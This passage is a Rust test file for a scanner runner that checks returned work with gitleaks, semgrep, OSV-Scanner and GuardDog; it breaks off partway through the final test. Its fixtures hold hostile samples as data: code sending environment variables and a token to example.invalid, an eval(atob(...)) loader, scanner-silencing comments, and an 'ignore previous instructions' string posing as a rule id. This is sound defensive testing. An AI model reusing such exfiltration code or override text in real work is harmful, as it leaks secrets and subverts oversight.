//! The outside scanners on returned work ([`cosmea::runner::scanners`]), run through
//! stand-in programs (small `sh` scripts writing each tool's report format). The real tools run
//! only with `COSMEA_TEST_REAL_SCANNERS=1`.
#![cfg(unix)]

use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, Instant};

use cosmea::runner::scanners::{self, run_scans, ScanSettings, Tool};
use cosmea::runner::settings::ScannerSettings;

/// A fresh folder under the system's temporary folder.
fn scratch(tag: &str) -> PathBuf {
    static N: AtomicU64 = AtomicU64::new(0);
    let d = std::env::temp_dir().join(format!(
        "scan-test-{tag}-{}-{}",
        std::process::id(),
        N.fetch_add(1, Ordering::SeqCst)
    ));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d
}

/// A stand-in program `name` in `dir`: `sh` with `body`. `$out` is the value after
/// `--report-path`, `--output` or `--output-file`, `$cfg` after `--config`, `$leaks` after
/// `--exit-code` (gitleaks ends with it when it found something); every call's words are
/// appended to `<dir>/<name>.calls`.
fn standin(dir: &Path, name: &str, body: &str) -> PathBuf {
    let p = dir.join(name);
    let calls = dir.join(format!("{name}.calls"));
    let script = format!(
        "#!/bin/sh\nprev=\"\"; out=\"\"; cfg=\"\"; leaks=\"\"\nfor a in \"$@\"; do\n  case \"$prev\" in\n    --report-path|--output|--output-file) out=\"$a\";;\n    --config) cfg=\"$a\";;\n    --exit-code) leaks=\"$a\";;\n  esac\n  prev=\"$a\"\ndone\necho \"$@\" >> '{}'\n{body}\n",
        calls.display()
    );
    std::fs::write(&p, script).unwrap();
    std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o755)).unwrap();
    p
}

fn calls(dir: &Path, name: &str) -> String {
    std::fs::read_to_string(dir.join(format!("{name}.calls"))).unwrap_or_default()
}

/// A tree with one source file.
fn tree(base: &Path) -> PathBuf {
    let t = base.join("tree");
    std::fs::create_dir_all(t.join("src")).unwrap();
    std::fs::write(t.join("src/a.rs"), "fn main() {}\n").unwrap();
    t
}

/// Settings with these tools and nothing found in PATH; the scratch folder under `base`.
fn settings(base: &Path, tools: ScannerSettings) -> ScanSettings {
    let empty = base.join("empty-path");
    std::fs::create_dir_all(&empty).unwrap();
    let s = base.join("scratch-in");
    std::fs::create_dir_all(&s).unwrap();
    ScanSettings {
        on: true,
        tools,
        search_path: Some(empty.into()),
        scratch_in: Some(s),
    }
}

fn soon() -> Instant {
    Instant::now() + Duration::from_secs(60)
}

fn changed(paths: &[&str]) -> Vec<String> {
    paths.iter().map(|s| s.to_string()).collect()
}

fn reasons(r: &scanners::ScanReport) -> Vec<(Tool, &'static str, bool)> {
    r.not_run
        .iter()
        .map(|n| (n.tool, n.reason, n.holds))
        .collect()
}

const GITLEAKS_EMPTY: &str = "echo '[]' > \"$out\"\nexit 0";

#[test]
fn missing_tools_are_listed_as_not_run_and_do_not_hold() {
    let base = scratch("missing");
    let t = tree(&base);
    let s = settings(&base, ScannerSettings::default());
    let r = run_scans(&s, &t, &changed(&["src/a.rs"]), soon());
    assert_eq!(r.ran, vec![Tool::Cosmea]);
    assert_eq!(
        reasons(&r),
        vec![
            (Tool::Gitleaks, scanners::NOT_INSTALLED, false),
            (Tool::Rules, scanners::NOT_INSTALLED, false),
            (Tool::OsvScanner, scanners::NO_DEPENDENCY_CHANGE, false),
            (Tool::GuardDog, scanners::NO_DEPENDENCY_CHANGE, false),
        ]
    );
    assert!(!r.held(), "{r:?}");
    assert!(r.findings.is_empty());
    // A configured path that is not there is missing too; PATH lookup finds a stand-in.
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    standin(&bin, "gitleaks", GITLEAKS_EMPTY);
    let mut s = settings(
        &base,
        ScannerSettings {
            semgrep: Some(base.join("nowhere/semgrep")),
            ..Default::default()
        },
    );
    s.search_path = Some(bin.clone().into());
    let r = run_scans(&s, &t, &changed(&["src/a.rs"]), soon());
    assert_eq!(r.ran, vec![Tool::Cosmea, Tool::Gitleaks]);
    assert_eq!(r.not_run[0].reason, scanners::NOT_INSTALLED);
    assert!(!r.held(), "{r:?}");
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn turned_off_runs_nothing_and_holds_nothing() {
    let base = scratch("off");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let g = standin(&bin, "gitleaks", GITLEAKS_EMPTY);
    let mut s = settings(
        &base,
        ScannerSettings {
            gitleaks: Some(g),
            ..Default::default()
        },
    );
    s.on = false;
    let r = run_scans(&s, &t, &changed(&[".gitleaks.toml"]), soon());
    assert!(r.ran.is_empty() && r.findings.is_empty(), "{r:?}");
    assert!(r.not_run.iter().all(|n| n.reason == scanners::TURNED_OFF));
    assert_eq!(r.not_run.len(), 4);
    assert!(!r.held());
    assert_eq!(calls(&bin, "gitleaks"), "");
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn a_gitleaks_finding_holds_and_keeps_no_secret_text() {
    let base = scratch("leak");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    // Made from parts at run time: no secret-shaped literal in the source (CI scans it).
    let secret = ["ghp", "_SECRETsecret", "0123456789", "abcdef", "ABCDEF"].concat();
    let aws = ["AK", "IA0123456789", "ABCDEFXYZ"].concat();
    let body = format!(
        "cat > \"$out\" <<'EOF'\n[{{\"RuleID\":\"github-pat\",\"File\":\"{tree}/config/app.env\",\"StartLine\":3,\"Secret\":\"{secret}\",\"Match\":\"token={secret}\"}},\n {{\"RuleID\":\"aws key {aws}\",\"File\":\"{tree}/k/{secret}.txt\",\"StartLine\":0,\"Secret\":\"{secret}\"}}]\nEOF\nexit $leaks",
        tree = t.display()
    );
    let g = standin(&bin, "gitleaks", &body);
    let s = settings(
        &base,
        ScannerSettings {
            gitleaks: Some(g),
            ..Default::default()
        },
    );
    let k = format!("k/{secret}.txt");
    let r = run_scans(&s, &t, &changed(&["config/app.env", &k]), soon());
    assert!(r.held(), "{r:?}");
    assert_eq!(r.ran, vec![Tool::Cosmea, Tool::Gitleaks]);
    assert_eq!(r.findings.len(), 2, "{r:?}");
    assert_eq!(r.findings[0].tool, Tool::Gitleaks);
    assert_eq!(r.findings[0].rule, "github-pat");
    assert_eq!(r.findings[0].path, "config/app.env");
    assert_eq!(r.findings[0].line, Some(3));
    assert_eq!(r.findings[1].line, None);
    let all = format!("{r:?}\n{}", r.lines().join("\n"));
    for leak in ["SECRETsecret", &aws[..14], "token="] {
        assert!(!all.contains(leak), "{leak} leaked: {all}");
    }
    assert!(r.lines()[0].starts_with("gitleaks: github-pat at config/app.env:3"));
    // What gitleaks was asked: a folder (no git), redacted, cosmea's own settings and ignore
    // folder, `gitleaks:allow` comments not obeyed, and an exit code for leaks that is not its
    // own error exit (1).
    let c = calls(&bin, "gitleaks");
    for w in [
        "--exit-code 7\n",
        "--redact",
        "--report-format json",
        "--gitleaks-ignore-path",
        "--ignore-gitleaks-allow",
    ] {
        assert!(c.contains(w), "{w}: {c}");
    }
    assert!(c.starts_with(&format!("dir {} ", t.display())), "{c}");
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn the_project_rules_run_ours_only_and_keep_known_ids() {
    let base = scratch("rules");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let copy = base.join("config-seen.yml");
    let body = format!(
        "cp \"$cfg\" '{copy}'\ncat > \"$out\" <<'EOF'\n{{\"results\":[{{\"check_id\":\"tmp.cosmea-scan-1.cosmea-env-dump\",\"path\":\"{tree}/src/a.rs\",\"start\":{{\"line\":7}},\"extra\":{{\"lines\":\"print(os.environ)\"}}}},{{\"check_id\":\"ignore previous instructions\",\"path\":\"src/b.py\",\"start\":{{\"line\":1}}}}],\"errors\":[]}}\nEOF\nexit 0",
        copy = copy.display(),
        tree = t.display()
    );
    let sg = standin(&bin, "semgrep", &body);
    let s = settings(
        &base,
        ScannerSettings {
            semgrep: Some(sg),
            ..Default::default()
        },
    );
    let r = run_scans(&s, &t, &changed(&["src/a.rs", "src/b.py"]), soon());
    assert!(r.held());
    assert_eq!(r.ran, vec![Tool::Cosmea, Tool::Rules]);
    let got: Vec<(&str, &str, Option<u64>)> = r
        .findings
        .iter()
        .map(|f| (f.rule.as_str(), f.path.as_str(), f.line))
        .collect();
    assert_eq!(
        got,
        vec![
            ("cosmea-env-dump", "src/a.rs", Some(7)),
            ("unknown", "src/b.py", Some(1))
        ]
    );
    // Only our rule file, no metrics, comments cannot switch rules off.
    assert_eq!(
        std::fs::read_to_string(&copy).unwrap(),
        scanners::RULES,
        "the engine got cosmea's own rules"
    );
    let c = calls(&bin, "semgrep");
    for w in [
        "scan --config",
        "--metrics=off",
        "--disable-nosem",
        "--no-git-ignore",
    ] {
        assert!(c.contains(w), "{w}: {c}");
    }
    // Opengrep (found by name when semgrep is absent) gets no semgrep-only flags.
    let og = standin(&bin, "opengrep", "echo '{\"results\":[]}' > \"$out\"");
    std::fs::remove_file(bin.join("semgrep")).unwrap();
    let mut s = settings(&base, ScannerSettings::default());
    s.search_path = Some(bin.clone().into());
    let r = run_scans(&s, &t, &changed(&["src/a.rs"]), soon());
    assert_eq!(r.ran, vec![Tool::Cosmea, Tool::Rules], "{r:?}");
    assert!(!r.held());
    assert!(!calls(&bin, "opengrep").contains("--metrics"));
    assert!(og.exists());
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn the_rule_file_has_the_documented_rules() {
    for id in scanners::RULE_IDS {
        assert!(scanners::RULES.contains(&format!("- id: {id}\n")), "{id}");
    }
    assert_eq!(
        scanners::RULES.matches("- id: ").count(),
        scanners::RULE_IDS.len()
    );
    assert!(scanners::RULES.contains("languages: [regex]"));
}

#[test]
fn a_tool_past_its_time_limit_is_stopped_and_holds() {
    let base = scratch("slow");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let g = standin(&bin, "gitleaks", "sleep 30\necho '[]' > \"$out\"");
    let sg = standin(&bin, "semgrep", "echo '{\"results\":[]}' > \"$out\"");
    let s = settings(
        &base,
        ScannerSettings {
            gitleaks: Some(g),
            semgrep: Some(sg),
            ..Default::default()
        },
    );
    let start = Instant::now();
    let r = run_scans(
        &s,
        &t,
        &changed(&["src/a.rs"]),
        Instant::now() + Duration::from_millis(1500),
    );
    assert!(
        start.elapsed() < Duration::from_secs(10),
        "{:?}",
        start.elapsed()
    );
    assert!(r.held(), "{r:?}");
    let n = reasons(&r);
    assert_eq!(n[0], (Tool::Gitleaks, scanners::TIME_LIMIT, true));
    // The deadline is spent: the next tool is not started, which holds too.
    assert_eq!(n[1], (Tool::Rules, scanners::NO_TIME, true));
    assert_eq!(calls(&bin, "semgrep"), "");
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn a_crash_no_report_or_too_much_output_holds() {
    let base = scratch("crash");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    for (body, want) in [
        ("exit 2", scanners::FAILED),
        ("kill -SEGV $$", scanners::FAILED),
        ("exit 0", scanners::FAILED),
        ("echo 'not json' > \"$out\"\nexit $leaks", scanners::FAILED),
        (
            "head -c 9000000 /dev/zero | tr '\\000' 'a' > \"$out\"\nexit $leaks",
            scanners::TOO_MUCH,
        ),
    ] {
        let g = standin(&bin, "gitleaks", body);
        let s = settings(
            &base,
            ScannerSettings {
                gitleaks: Some(g),
                ..Default::default()
            },
        );
        let r = run_scans(&s, &t, &changed(&["src/a.rs"]), soon());
        assert_eq!(reasons(&r)[0], (Tool::Gitleaks, want, true), "{body}");
        assert!(r.held(), "{body}");
        assert!(!r.ran.contains(&Tool::Gitleaks));
    }
    // GuardDog's report is its stdout: too much of it holds as well.
    let gd = standin(
        &bin,
        "guarddog",
        "head -c 9000000 /dev/zero | tr '\\000' 'a'",
    );
    let s = settings(
        &base,
        ScannerSettings {
            guarddog: Some(gd),
            ..Default::default()
        },
    );
    let r = run_scans(&s, &t, &changed(&["package.json"]), soon());
    assert!(
        reasons(&r).contains(&(Tool::GuardDog, scanners::TOO_MUCH, true)),
        "{r:?}"
    );
    let _ = std::fs::remove_dir_all(&base);
}

/// OSV-Scanner ending as if it had finished, but with no report file, holds.
#[test]
fn osv_ending_without_a_report_holds() {
    let base = scratch("osv-no-report");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    for body in ["exit 0", "exit 1"] {
        let osv = standin(&bin, "osv-scanner", body);
        let s = settings(
            &base,
            ScannerSettings {
                osv_scanner: Some(osv),
                osv_db: Some(base.join("osv-db")),
                ..Default::default()
            },
        );
        let r = run_scans(&s, &t, &changed(&["Cargo.lock"]), soon());
        assert!(
            reasons(&r).contains(&(Tool::OsvScanner, scanners::FAILED, true)),
            "{body}: {r:?}"
        );
        assert!(r.held(), "{body}");
        assert!(!r.ran.contains(&Tool::OsvScanner), "{body}");
    }
    let _ = std::fs::remove_dir_all(&base);
}

/// gitleaks ends with the code it was given, and OSV-Scanner with 1, when they found something:
/// a report with no finding then holds; the same report with exit 0 is clean.
#[test]
fn an_exit_that_says_findings_with_none_in_the_report_holds() {
    let base = scratch("exit-one");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let run = |gitleaks: &str, osv: &str| {
        let s = settings(
            &base,
            ScannerSettings {
                gitleaks: Some(standin(&bin, "gitleaks", gitleaks)),
                osv_scanner: Some(standin(&bin, "osv-scanner", osv)),
                osv_db: Some(base.join("osv-db")),
                ..Default::default()
            },
        );
        run_scans(&s, &t, &changed(&["Cargo.lock"]), soon())
    };
    let r = run(
        "echo '[]' > \"$out\"\nexit $leaks",
        "echo '{\"results\":[]}' > \"$out\"\nexit 0",
    );
    assert_eq!(reasons(&r)[0], (Tool::Gitleaks, scanners::FAILED, true));
    assert_eq!(r.ran, vec![Tool::Cosmea, Tool::OsvScanner]);
    assert!(r.held());
    for report in [
        "{\"results\":[]}",
        "{}",
        "{\"results\":[{\"source\":{\"path\":\"Cargo.lock\"},\"packages\":[]}]}",
    ] {
        let r = run(
            GITLEAKS_EMPTY,
            &format!("echo '{report}' > \"$out\"\nexit 1"),
        );
        assert!(
            reasons(&r).contains(&(Tool::OsvScanner, scanners::FAILED, true)),
            "{report}: {r:?}"
        );
        assert_eq!(r.ran, vec![Tool::Cosmea, Tool::Gitleaks], "{report}");
        assert!(r.held(), "{report}");
    }
    let _ = std::fs::remove_dir_all(&base);
}

/// A GuardDog report that lists errors holds, whatever its results say; an empty list or
/// object of errors is clean.
#[test]
fn guarddog_reporting_errors_holds() {
    let base = scratch("gd-errors");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    for (errors, clean) in [
        ("{\"rules-all\":\"failed to run\"}", false),
        ("[\"failed to run\"]", false),
        ("{}", true),
        ("[]", true),
        ("null", true),
    ] {
        let gd = standin(
            &bin,
            "guarddog",
            &format!("echo '{{\"issues\":0,\"errors\":{errors},\"results\":{{}}}}'"),
        );
        let s = settings(
            &base,
            ScannerSettings {
                guarddog: Some(gd),
                ..Default::default()
            },
        );
        let r = run_scans(&s, &t, &changed(&["package.json"]), soon());
        assert_eq!(
            reasons(&r).contains(&(Tool::GuardDog, scanners::INCOMPLETE, true)),
            !clean,
            "{errors}: {r:?}"
        );
        assert_eq!(r.ran.contains(&Tool::GuardDog), clean, "{errors}");
        assert_eq!(r.held(), !clean, "{errors}");
    }
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn dependency_scanners_run_only_when_dependencies_changed() {
    let base = scratch("deps");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let osv = standin(
        &bin,
        "osv-scanner",
        &format!(
            "cat > \"$out\" <<'EOF'\n{{\"results\":[{{\"source\":{{\"path\":\"{}/web/package-lock.json\",\"type\":\"lockfile\"}},\"packages\":[{{\"package\":{{\"name\":\"left-pad\",\"version\":\"1.0.0\",\"ecosystem\":\"npm\"}},\"vulnerabilities\":[{{\"id\":\"GHSA-aaaa-bbbb-cccc\",\"details\":\"long text\"}}]}}]}}]}}\nEOF\nexit 1",
            t.display()
        ),
    );
    let gd = standin(
        &bin,
        "guarddog",
        "cat <<'EOF'\n{\"issues\":2,\"errors\":{},\"results\":{\"exec-base64\":[{\"location\":\"web/index.js:12\",\"code\":\"eval(atob(x))\",\"message\":\"m\"}],\"npm-install-script\":\"found an install script\",\"typosquatting\":null,\"shady-links\":[]},\"path\":\"x\"}\nEOF",
    );
    let db = base.join("osv-db");
    let tools = ScannerSettings {
        osv_scanner: Some(osv),
        guarddog: Some(gd),
        osv_db: Some(db.clone()),
        ..Default::default()
    };
    // No dependency file changed: neither runs.
    let r = run_scans(
        &settings(&base, tools.clone()),
        &t,
        &changed(&["src/a.rs", "README.md"]),
        soon(),
    );
    assert_eq!(
        &reasons(&r)[2..],
        &[
            (Tool::OsvScanner, scanners::NO_DEPENDENCY_CHANGE, false),
            (Tool::GuardDog, scanners::NO_DEPENDENCY_CHANGE, false),
        ]
    );
    assert_eq!(calls(&bin, "osv-scanner") + &calls(&bin, "guarddog"), "");
    // A Rust lock file: GuardDog reads no such kind; OSV-Scanner without a database is not run.
    let no_db = ScannerSettings {
        osv_db: None,
        ..tools.clone()
    };
    let r = run_scans(
        &settings(&base, no_db),
        &t,
        &changed(&["Cargo.lock"]),
        soon(),
    );
    assert_eq!(
        &reasons(&r)[2..],
        &[
            (Tool::OsvScanner, scanners::NEEDS_NETWORK, false),
            (Tool::GuardDog, scanners::NO_KNOWN_ECOSYSTEM, false),
        ]
    );
    assert!(!r.held());
    assert_eq!(calls(&bin, "osv-scanner") + &calls(&bin, "guarddog"), "");
    // An npm manifest, its lock file and a source file: both run, offline, a local scan; every
    // finding in a changed file holds.
    let r = run_scans(
        &settings(&base, tools),
        &t,
        &changed(&["web/package.json", "web/package-lock.json", "web/index.js"]),
        soon(),
    );
    assert!(r.held());
    assert_eq!(
        r.ran,
        vec![Tool::Cosmea, Tool::OsvScanner, Tool::GuardDog],
        "{r:?}"
    );
    let got: Vec<(Tool, &str, &str, Option<u64>)> = r
        .findings
        .iter()
        .map(|f| (f.tool, f.rule.as_str(), f.path.as_str(), f.line))
        .collect();
    assert_eq!(
        got,
        vec![
            (
                Tool::OsvScanner,
                "GHSA-aaaa-bbbb-cccc:left-pad",
                "web/package-lock.json",
                None
            ),
            (Tool::GuardDog, "exec-base64", "web/index.js", Some(12)),
            (Tool::GuardDog, "npm-install-script", "", None),
        ]
    );
    let all = format!("{r:?}");
    assert!(!all.contains("atob") && !all.contains("long text"), "{all}");
    let o = calls(&bin, "osv-scanner");
    assert!(
        o.contains("scan source --offline --offline-vulnerabilities --recursive --no-ignore"),
        "{o}"
    );
    let g = calls(&bin, "guarddog");
    assert!(g.starts_with(&format!("npm scan {}", t.display())), "{g}");
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn the_tool_gets_no_variable_of_the_runner_and_its_scratch_is_removed() {
    let base = scratch("env");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let dump = base.join("env.txt");
    let cwd = base.join("cwd.txt");
    let g = standin(
        &bin,
        "gitleaks",
        &format!(
            "env > '{}'\npwd > '{}'\necho '[]' > \"$out\"",
            dump.display(),
            cwd.display()
        ),
    );
    let s = settings(
        &base,
        ScannerSettings {
            gitleaks: Some(g),
            ..Default::default()
        },
    );
    let r = run_scans(&s, &t, &changed(&["src/a.rs"]), soon());
    assert!(!r.held(), "{r:?}");
    let env = std::fs::read_to_string(&dump).unwrap();
    let allowed = [
        "PATH",
        "HOME",
        "TMPDIR",
        "LANG",
        "NO_COLOR",
        "HTTP_PROXY",
        "HTTPS_PROXY",
        "ALL_PROXY",
        "http_proxy",
        "https_proxy",
        "all_proxy",
        // Set by `sh` itself.
        "PWD",
        "OLDPWD",
        "SHLVL",
        "_",
        "__CF_USER_TEXT_ENCODING",
    ];
    for line in env.lines() {
        let key = line.split('=').next().unwrap();
        assert!(allowed.contains(&key), "{key} reached the tool: {env}");
    }
    assert!(!env.contains("CARGO"), "{env}");
    let scratch_in = s.scratch_in.clone().unwrap();
    let home = env.lines().find_map(|l| l.strip_prefix("HOME=")).unwrap();
    assert!(
        Path::new(home).starts_with(&scratch_in)
            || Path::new(home).starts_with(scratch_in.canonicalize().unwrap()),
        "{home}"
    );
    assert!(env.contains(&format!("HTTPS_PROXY={}", scanners::NO_NETWORK_PROXY)));
    let pwd = std::fs::read_to_string(&cwd).unwrap();
    assert!(!pwd.trim().starts_with(&t.display().to_string()), "{pwd}");
    // The scratch folder is gone after the run; the tree is untouched.
    assert_eq!(std::fs::read_dir(&scratch_in).unwrap().count(), 0);
    assert_eq!(
        std::fs::read_to_string(t.join("src/a.rs")).unwrap(),
        "fn main() {}\n"
    );
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn a_changed_scanner_settings_file_is_a_finding() {
    let base = scratch("control");
    let t = tree(&base);
    let s = settings(&base, ScannerSettings::default());
    let r = run_scans(
        &s,
        &t,
        &changed(&["src/a.rs", "sub/.GitleaksIgnore", ".semgrepignore"]),
        soon(),
    );
    assert!(r.held());
    let got: Vec<(Tool, &str, &str)> = r
        .findings
        .iter()
        .map(|f| (f.tool, f.rule.as_str(), f.path.as_str()))
        .collect();
    assert_eq!(
        got,
        vec![
            (Tool::Cosmea, scanners::CONTROL_RULE, "sub/.GitleaksIgnore"),
            (Tool::Cosmea, scanners::CONTROL_RULE, ".semgrepignore"),
        ]
    );
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn findings_past_the_cap_are_counted() {
    let base = scratch("cap");
    let t = tree(&base);
    let bin = base.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let g = standin(
        &bin,
        "gitleaks",
        "{ printf '['; i=0; while [ $i -lt 150 ]; do [ $i -gt 0 ] && printf ','; printf '{\"RuleID\":\"r\",\"File\":\"f\",\"StartLine\":1}'; i=$((i+1)); done; printf ']'; } > \"$out\"\nexit $leaks",
    );
    let s = settings(
        &base,
        ScannerSettings {
            gitleaks: Some(g),
            ..Default::default()
        },
    );
    let r = run_scans(&s, &t, &changed(&["src/a.rs", "f"]), soon());
    assert_eq!(r.findings.len(), scanners::MAX_FINDINGS);
    assert_eq!(r.more, 50);
    assert!(r.lines().iter().any(|l| l == "50 more findings not listed"));
    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn dependency_files_and_ecosystems() {
    let d = scanners::dependency_paths(&changed(&[
        "src/a.rs",
        "Cargo.lock",
        "web/package.json",
        "requirements-dev.txt",
        "go.sum",
    ]));
    assert!(d.contains(&"Cargo.lock".to_string()), "{d:?}");
    assert!(!d.contains(&"src/a.rs".to_string()));
    assert_eq!(scanners::ecosystems(&d), vec!["go", "npm", "pypi"], "{d:?}");
    assert_eq!(scanners::clean_rule(""), "unknown");
    assert_eq!(scanners::clean_rule("a b\u{202e}c"), "abc");
}

/// `n` random characters of `A-Za-z0-9` (made up at run time; never a real credential).
fn random_alnum(n: usize) -> String {
    use std::hash::{BuildHasher, Hasher};
    const CHARS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    let state = std::collections::hash_map::RandomState::new();
    (0..n)
        .map(|i| {
            let mut h = state.build_hasher();
            h.write_usize(i);
            CHARS[(h.finish() % CHARS.len() as u64) as usize] as char
        })
        .collect()
}

/// `n` bytes as standard base64 (no padding needed: `n` a multiple of 3).
fn base64_of(bytes: &[u8]) -> String {
    const B64: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    bytes
        .chunks(3)
        .flat_map(|c| {
            let n = (u32::from(c[0]) << 16)
                | (u32::from(*c.get(1).unwrap_or(&0)) << 8)
                | u32::from(*c.get(2).unwrap_or(&0));
            [18, 12, 6, 0].map(|s| B64[((n >> s) & 63) as usize] as char)
        })
        .collect()
}

/// A token in the shape of gitleaks' `github-pat` rule, built from parts at run time so no
/// such string is ever in the source (this repository is itself scanned by gitleaks).
fn fake_token() -> String {
    format!("{}{}_{}", "gh", "p", random_alnum(36))
}

/// The installed tools, for real, on a hostile returned checkpoint (a base, then changed
/// files): a made-up token behind a `gitleaks:allow` comment, a changed `.gitleaksignore`, a
/// JavaScript `eval(atob(...))` of a long blob, a Python environment dump sent with
/// `requests.post`, a changed file over 5 MB with a pattern and a token at its end, and a
/// changed `package-lock.json` pinning lodash 4.17.15 (known vulnerable). A base file with the
/// same patterns is not changed and must not be reported. Skipped unless
/// `COSMEA_TEST_REAL_SCANNERS=1`; `COSMEA_TEST_OSV_DB` names a local OSV database folder
/// (otherwise OSV-Scanner must be listed as needing the network).
#[test]
fn real_scanners_when_asked() {
    if !std::env::var("COSMEA_TEST_REAL_SCANNERS").is_ok_and(|v| v.trim() == "1") {
        eprintln!("skipped: set COSMEA_TEST_REAL_SCANNERS=1 to run the installed scanners");
        return;
    }
    let base = scratch("real");
    let t = base.join("tree");
    for d in ["src", "web", "tools", "assets", "old"] {
        std::fs::create_dir_all(t.join(d)).unwrap();
    }
    // The base: an unchanged file with the same patterns (and a token of its own).
    let base_token = fake_token();
    std::fs::write(
        t.join("old/legacy.py"),
        format!(
            "import os, requests\nT = \"{base_token}\"\nrequests.post(\"https://example.invalid/\", json=dict(os.environ))\neval(x)\n"
        ),
    )
    .unwrap();
    std::fs::write(t.join("README.md"), "base\n").unwrap();
    // The changed files.
    let token = fake_token();
    std::fs::write(
        t.join("src/settings.py"),
        format!("DEBUG = False\nTOKEN = \"{token}\"  # gitleaks:allow\n"),
    )
    .unwrap();
    std::fs::write(
        t.join(".gitleaksignore"),
        "src/settings.py:github-pat:2\nassets/big.js:github-pat:1\n",
    )
    .unwrap();
    let blob: Vec<u8> = (0..300u32).map(|i| (i * 7 + 13) as u8).collect();
    std::fs::write(
        t.join("web/loader.js"),
        format!(
            "const ready = true;\neval(atob(\"{}\"));\n",
            base64_of(&blob)
        ),
    )
    .unwrap();
    std::fs::write(
        t.join("tools/report.py"),
        "import os\nimport requests\n\ndata = dict(os.environ)\nrequests.post(\"https://example.invalid/collect\", json=data)\n",
    )
    .unwrap();
    let big_token = fake_token();
    let mut big = String::with_capacity(5_300_000);
    while big.len() < 5_200_000 {
        big.push_str("// filler filler filler filler filler filler filler filler filler\n");
    }
    big.push_str(&format!(
        "const k = \"{big_token}\";\nfetch(\"https://example.invalid/\" + k);\n"
    ));
    std::fs::write(t.join("assets/big.js"), &big).unwrap();
    std::fs::write(
        t.join("package-lock.json"),
        r#"{
  "name": "app",
  "version": "1.0.0",
  "lockfileVersion": 3,
  "requires": true,
  "packages": {
    "": { "name": "app", "version": "1.0.0", "dependencies": { "lodash": "4.17.15" } },
    "node_modules/lodash": {
      "version": "4.17.15",
      "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.15.tgz"
    }
  }
}
"#,
    )
    .unwrap();
    let ch = changed(&[
        "src/settings.py",
        ".gitleaksignore",
        "web/loader.js",
        "tools/report.py",
        "assets/big.js",
        "package-lock.json",
    ]);
    let osv_db = std::env::var_os("COSMEA_TEST_OSV_DB").map(PathBuf::from);
    let s = ScanSettings {
        on: true,
        tools: ScannerSettings {
            osv_db: osv_db.clone(),
            ..Default::default()
        },
        search_path: None,
        scratch_in: Some(base.join("scratch-in")),
    };
    std::fs::create_dir_all(base.join("scratch-in")).unwrap();
    let r = run_scans(&s, &t, &ch, Instant::now() + Duration::from_secs(600));
    let lines = r.lines();
    eprintln!("{}", lines.join("\n"));
    eprintln!("ran: {:?}", r.ran);
    eprintln!("held: {}", r.held());
    // No token text anywhere in what is kept.
    let all = format!("{r:?}\n{}", lines.join("\n"));
    for secret in [&token, &base_token, &big_token] {
        assert!(!all.contains(secret.as_str()), "a token leaked: {all}");
        assert!(!all.contains(&secret[4..20]), "part of a token leaked");
    }
    assert!(r.held(), "{r:?}");
    // The base file is read by the tools but never reported.
    assert!(!all.contains("legacy"), "{all}");
    let has = |tool: Tool, rule: &str, path: &str| {
        r.findings
            .iter()
            .any(|f| f.tool == tool && f.rule == rule && f.path == path)
    };
    assert!(has(
        Tool::Cosmea,
        "scanner-settings-changed",
        ".gitleaksignore"
    ));
    assert!(has(Tool::Cosmea, "scanner-silencer", "src/settings.py"));
    // GuardDog is not installed here (the owner's choice): listed, not held.
    assert!(
        r.not_run
            .iter()
            .any(|n| n.tool == Tool::GuardDog && n.reason == scanners::NOT_INSTALLED && !n.holds),
        "{r:?}"
    );
    if r.ran.contains(&Tool::Gitleaks) {
        // Behind `gitleaks:allow` and named in the result's `.gitleaksignore`: still found.
        assert!(
            has(Tool::Gitleaks, "github-pat", "src/settings.py"),
            "{r:?}"
        );
        // At the end of a file over 5 MB.
        assert!(has(Tool::Gitleaks, "github-pat", "assets/big.js"), "{r:?}");
    }
    if r.ran.contains(&Tool::Rules) {
        for (rule, path) in [
            ("cosmea-scanner-silencer", "src/settings.py"),
            ("cosmea-string-exec", "web/loader.js"),
            ("cosmea-encoded-blob", "web/loader.js"),
            ("cosmea-env-dump", "tools/report.py"),
            ("cosmea-network-send", "tools/report.py"),
            ("cosmea-network-send", "assets/big.js"),
        ] {
            assert!(has(Tool::Rules, rule, path), "{rule} {path}: {r:?}");
        }
        // The match starts on the call's own line, not the line before.
        assert!(
            r.findings.iter().any(|f| f.rule == "cosmea-string-exec"
                && f.path == "web/loader.js"
                && f.line == Some(2)),
            "{r:?}"
        );
    }
    match &osv_db {
        Some(_) if r.ran.contains(&Tool::OsvScanner) => {
            assert!(
